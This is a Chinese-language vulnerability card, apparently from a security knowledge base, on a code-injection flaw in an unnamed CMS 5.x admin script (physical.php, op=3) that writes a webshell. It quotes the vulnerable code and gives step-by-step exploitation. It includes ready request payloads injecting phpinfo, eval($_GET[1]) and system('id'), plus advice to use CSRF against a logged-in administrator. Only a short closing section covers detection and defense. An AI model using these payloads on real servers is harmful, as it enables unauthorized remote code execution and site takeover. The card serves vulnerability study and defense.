---
id: web-php-rce-cms5-physical-copyindx-fmodule-type-injection
title: 某 CMS 5.x 后台 physical.php Copyindx 把 $type 直接插进模板写 xxx/index.php：op=3 传 valphy 的 val[2] 作 $type 构造 PHP 代码注入 getshell（无需上传图片，可结合 CSRF 一键触发）
type: scenario
domain: web
path: web/php/rce
technique: cms5-physical-copyindx-fmodule-type-injection
tags:
- php
- cms
- rce
- code-injection
- copyindx
- physical
- fmodule
- admin
- csrf
- getshell
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
affected_versions: 5.x（原文：6.0 版本已修复）
verification:
  verified_by: verifier-V1475
  verified_at: '2026-12-21T14:59:15+08:00'
  notes: 已对照原文 0x03 核对：physical.php op=3 分支对 val[1] 按 / 拆分、filedir 不存在则 mkdir、fileaddr[1]==index.php 时 Copyindx("../../../".$val[1],$val[2])，Copyindx 把 $type 原样拼入 $fmodule=$type 模板写文件，与原文一致；无需上传图片、可结合 CSRF 为原文声明。原文未给完整请求行，卡片 PoC 按 explode 逻辑重建并已注明（confidence medium）。affected_versions 5.x/6.0 修复为原文表述；dedup 复核无同链卡。
url: /docs/web/php/rce/web-php-rce-cms5-physical-copyindx-fmodule-type-injection/
draft: false
kb_aliases:
- Copyindx 代码注入 getshell
- physical.php op=3 getshell
- fmodule=$type 代码注入
- xxx/index.php getshell
- 后台 Copyindx 写文件注入
- 某 CMS 5.x 后台 getshell
---

## 一句话结论

某 CMS 5.x 的 `admin/app/physical/physical.php` 在 `op=3` 分支里：`$fileaddr=explode('/',$val[1]);` 建好 `$filedir` 后，若 `$fileaddr[1]=="index.php"` 就调用 `Copyindx("../../../".$val[1], $val[2])`；而 `Copyindx($newindx,$type)` 把 `$type` 原样插进模板 `$fmodule=$type;` 并写入 `$newindx`。攻击者用 `valphy` 让 `$val[1]` 指向 `xxx/index.php`、`$val[2]` 填 PHP 代码，即生成可执行 webshell `http://host/<路径>/xxx/index.php`——无需上传图片，且可结合 CSRF 一键触发。

## 原理

- **漏洞代码**（`admin/app/physical/physical.php` case 3）：
  ```php
  case 3:
     $fileaddr=explode('/',$val[1]);
     $filedir="../../../".$fileaddr[0];
     if(!file_exists($filedir)){ @mkdir ($filedir, 0777); }
     if($fileaddr[1]=="index.php"){
        Copyindx("../../../".$val[1],$val[2]);
     }
  ```
- **Copyindx 的实现**（`admin/include/global.func.php`）：
  ```php
  function Copyindx($newindx,$type){
     if(!file_exists($newindx)){
        $oldcont ="<?php\n# xxx Enterprise Content Management System \n# Copyright (C) xxx Co.,Ltd ...\n\$filpy = basename(dirname(__FILE__));\n\$fmodule=$type;\nrequire_once '../include/module.php'; \nrequire_once \$module; \n# ...\n?>";
        $fp = fopen($newindx,w);
        fputs($fp, $oldcont);
        fclose($fp);
     }
  }
  ```
  模板是双引号字符串，`$type` 被 PHP 插值成 `$val[2]` 的原样文本。
- **可控点**：`$val = explode('|', $valphy)`，`$val[1]` 形如 `xxx/index.php`：`$fileaddr[0]="xxx"` 被 `mkdir`（不存在则 `@mkdir(...,0777)`）、`$fileaddr[1]="index.php"` 命中条件，`$newindx="../../../xxx/index.php"`，`$val[2]` 成为 `$type` 写入 `$fmodule=$type;`。
- **为什么是代码注入**：模板中 `$type` 没有引号包裹，任意 `$val[2]` 都会成为 PHP 语句。如传 `1;phpinfo();/*` → 写入 `$fmodule=1;phpinfo();/*;`，后面的模板被块注释吞掉（文件到 EOF 结束，PHP 合法）；也可用 `1;eval($_GET[1]);/*`、`1;system($_GET[1]);/*` 等。
- **文件名限制**：条件要求 `$fileaddr[1]=="index.php"`，因此文件名固定为 `index.php`；目录名 `xxx` 任意（不存在会自动创建）。
- **与 CVE-2017-11347 补丁绕过（Copyfile）的区别**（原文 0x03.1 声明）：触发函数是 Copyindx 而非 Copyfile；不是文件包含而是任意内容写入；不需要上传图片；可结合 CSRF 实现一键 Getshell。
- **PoC 说明**：原文只给出「生成的 shell 地址 `http://localhost/某CMS/xxx/index.php`」与「`$type` 直接赋值给 `$fmodule` 并写入文件内容，可构造 payload 直接 getshell」，未给出完整请求行；下列 `valphy` 写法按 `explode('|')`/`explode('/')` 逻辑重建，同款 `valphy` 形态见 0x02 payload `test|<path>|1`。

## 触发条件

- 目标为某 CMS 5.x（原文称 6.0 已修复），后台 `admin/app/physical/physical.php` 存在 `op=3` 的 Copyindx 分支。
- 攻击者拥有后台管理员权限（漏洞在 admin 下；或结合 CSRF 诱导已登录管理员触发）。
- `valphy` 可控制：`$val[1]` 为 `xxx/index.php`，`$val[2]` 为注入的 `$type` 代码。
- 目标 `xxx/index.php` 尚不存在（`file_exists` 为假才写）；`xxx` 目录不存在时脚本会自动 `mkdir`，Web 需可访问该目录且 PHP 可写。

## 利用步骤

1. 确认后台可访问 `admin/app/physical/physical.php`（管理员会话）。
2. 选一个 Web 可访问且不存在的目录名 `xxx`（`$fileaddr[0]`，纯目录名）。
3. 构造 `valphy`：`test|xxx/index.php|1;phpinfo();/*`（第一段任意，`$val[1]="xxx/index.php"`，`$val[2]` 为注入串）。
4. 发送请求：`/admin/app/physical/physical.php?action=op&op=3&valphy=test|xxx/index.php|1;phpinfo();/*`。
5. 访问 `http://localhost/某CMS/xxx/index.php`，执行注入代码（如 phpinfo 或 `eval($_GET[1])`）。
6. 若要一键触发：把带 payload 的 URL 诱导已登录后台的管理员浏览器访问（结合 CSRF，原文提及）。

## PoC

```http
GET /admin/app/physical/physical.php?action=op&op=3&valphy=test|xxx/index.php|1;phpinfo();/* HTTP/1.1
Host: target
Cookie: <管理员会话>

# 之后访问生成的文件（位于 Web 根下的 xxx/）
GET /xxx/index.php HTTP/1.1
Host: target
```

说明：原文未给出完整请求示例，仅给出 shell 地址 `http://localhost/某CMS/xxx/index.php`；`valphy` 按 `|` 拆出 `$val`，`$val[2]` 即 `$type` 注入 `$fmodule=$type;`。要带参数执行可用 `valphy=test|xxx/index.php|1;eval($_GET[1]);/*`，访问 `xxx/index.php?1=system('id')`。

## 变体与关联

- 同文章同文件的其他两处：[[web-php-rce-cms5-physical-copyfile-icon-backslash-getshell]]（CVE-2017-11347 补丁绕过：Copyfile 复制上传 ico）、[[web-php-rce-cms5-olupdate-sqlfile-string-sqlist-write]]（olupdate.php 写 sqlist.php）。
- 其他「后台把请求参数写进生成文件」：[[web-php-rce-phpcms-block-template-cache-write-include]]。
- 变体：`$val[2]` 注入 `eval($_POST[x])`/`assert`/`system` 等；`xxx` 用任意可写目录名；`filedir` 不存在由脚本自动创建，无需预建目录。
- 边界：`xxx/index.php` 必须不存在（已存在则 `file_exists` 为真不覆盖）；`$fileaddr[1]` 必须严格等于 `index.php`；升级 6.0、对 `valphy` 白名单过滤（目录名 `[a-z0-9]+`、固定 `index.php`）、或不再把 `$type` 拼入模板代码即失效。PoC 请求格式为按代码重建，原文未给完整行（confidence 取 medium）。

## 检测与防御

- 升级到 6.0（原文）；Copyindx 模板不要把 `$type` 拼入代码（用常量映射/白名单），目录名白名单并禁止 `..`/分隔符。
- 检测：`physical.php?action=op&op=3` 且 `valphy` 含 `|`、`index.php`、`;`、`/*`；Web 根下新目录出现含 `$fmodule=` 的 `index.php`；管理员会话的跨站请求（CSRF）。
- 防御 CSRF：后台表单 token、SameSite Cookie、来源校验。
